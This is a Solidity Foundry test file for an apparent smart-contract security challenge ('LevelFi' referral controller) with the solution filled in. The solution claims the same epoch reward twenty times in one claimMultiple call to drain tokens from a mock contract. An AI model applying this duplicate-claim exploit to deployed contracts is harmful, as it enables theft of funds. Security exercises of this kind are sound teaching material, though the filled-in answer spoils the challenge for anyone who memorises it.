// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "forge-std/console.sol";
import {MockToken, LevelReferralController} from "@src/3_LevelFi/ReferralController.sol";

contract ReferralControllerTest is Test {
    // ATTENTION! 
    // YOU CAN'T CHANGE states, constructor AND isSolved()
    // YOU CAN'T USE 0x10 Private key
    MockToken public levelToken;
    LevelReferralController public controller;

    constructor() {
        address owner = vm.addr(0x10);
        vm.startPrank(owner);
        levelToken = new MockToken();
        controller = new LevelReferralController(address(levelToken));

        levelToken.mint(address(controller), 100_000 * 10 ** 18);

        // Your legal tokens
        controller.setEpochReward(25, address(this), 250 * 10 ** 18);
        vm.stopPrank();
    }

    function testExploitLevel() public {
        /* YOUR EXPLOIT GOES HERE */

        // solution
        uint256[] memory maliciousArray = new uint256[](20);
        for (uint256 i = 0; i < 20; i++) {
            maliciousArray[i] = 25;
        }
        controller.claimMultiple(maliciousArray);
        //----------

        assertTrue(isSolved(), "Exploit failed");
    }

    // GOAL: Get the required amount of tokens to your address.
    function isSolved() internal view returns (bool) {
        return levelToken.balanceOf(address(this)) >= 5000 * 10 ** 18;
    }
    
}
